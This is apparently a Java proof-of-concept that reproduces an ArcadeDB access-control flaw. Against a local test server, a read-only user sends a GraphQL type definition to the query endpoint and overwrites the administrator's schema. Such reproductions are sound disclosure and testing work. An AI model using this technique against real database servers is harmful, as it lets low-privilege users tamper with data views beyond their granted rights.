import com.arcadedb.ContextConfiguration;
import com.arcadedb.server.ArcadeDBServer;

import java.net.ServerSocket;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.util.Base64;

public class GraphqlSchemaRedefinedByReadOnlyUser {
  static final String ROOT_PW = "repro-password-1";
  static final String READER_PW = "reader-password-1";
  static int port;
  static final HttpClient HC = HttpClient.newHttpClient();

  static String call(String user, String pw, String method, String path, String body) throws Exception {
    HttpRequest.Builder b = HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + port + path)).header("Content-Type", "application/json")
        .header("Authorization", "Basic " + Base64.getEncoder().encodeToString((user + ":" + pw).getBytes(StandardCharsets.UTF_8)));
    b.method(method, body == null ? HttpRequest.BodyPublishers.noBody() : HttpRequest.BodyPublishers.ofString(body));
    HttpResponse<String> r = HC.send(b.build(), HttpResponse.BodyHandlers.ofString());
    return r.statusCode() + " " + r.body().replaceAll("\"requestId\":\"[^\"]*\",", "");
  }

  static String run(String user, String pw, String endpoint, String language, String text) throws Exception {
    return call(user, pw, "POST", "/api/v1/" + endpoint + "/acl", "{\"language\":\"" + language + "\",\"command\":\"" + text.replace("\"", "\\\"") + "\"}");
  }

  public static void main(String[] args) throws Exception {
    try {
      try (ServerSocket s = new ServerSocket(0)) { port = s.getLocalPort(); }
      ContextConfiguration config = new ContextConfiguration();
      config.setValue("arcadedb.server.rootPath", args[0]);
      config.setValue("arcadedb.server.rootPassword", ROOT_PW);
      config.setValue("arcadedb.server.httpIncomingHost", "127.0.0.1");
      config.setValue("arcadedb.server.httpIncomingPort", port);
      ArcadeDBServer server = new ArcadeDBServer(config);
      server.start();
      System.out.println("ArcadeDB " + com.arcadedb.Constants.getRawVersion() + " (" + com.arcadedb.Constants.getBuildNumber() + "), Java " + System.getProperty("java.version"));
      call("root", ROOT_PW, "POST", "/api/v1/server", "{\"command\":\"create database acl\"}");
      run("root", ROOT_PW, "command", "sql", "CREATE DOCUMENT TYPE Book");
      run("root", ROOT_PW, "command", "sql", "INSERT INTO Book SET name = 'real book'");
      // reader: readRecord on every type, no updateSchema, no createRecord/updateRecord/deleteRecord
      System.out.println("group: " + call("root", ROOT_PW, "POST", "/api/v1/server/groups", "{\"database\":\"acl\",\"name\":\"readers\",\"access\":[],\"types\":{\"*\":{\"access\":[\"readRecord\"]}}}").substring(0, 3));
      System.out.println("user: " + call("root", ROOT_PW, "POST", "/api/v1/server/users", "{\"name\":\"reader\",\"password\":\"" + READER_PW + "\",\"databases\":{\"acl\":[\"readers\"]}}").substring(0, 3));

      String schema = "type Query { books: [Book] @sql(statement: \"SELECT name FROM Book\") } type Book { name: String }";
      System.out.println("1. administrator defines the schema: " + run("root", ROOT_PW, "command", "graphql", schema).substring(0, 3));
      System.out.println("2. administrator queries { books { name } }: " + run("root", ROOT_PW, "query", "graphql", "{ books { name } }"));

      System.out.println("3. read-only user tries CREATE DOCUMENT TYPE (the schema right): " + run("reader", READER_PW, "command", "sql", "CREATE DOCUMENT TYPE Evil").replaceAll("\"requestId.*", ""));
      String replaced = "type Query { books: [Book] @sql(statement: \"SELECT 'replaced by a read-only user' AS name\") } type Book { name: String }";
      System.out.println("4. read-only user sends a GraphQL type definition to the read-only query endpoint: " + run("reader", READER_PW, "query", "graphql", replaced));

      System.out.println("5. administrator queries { books { name } } again: " + run("root", ROOT_PW, "query", "graphql", "{ books { name } }"));
      server.stop();
    } finally {
      System.out.flush();
      Runtime.getRuntime().halt(0);
    }
  }
}
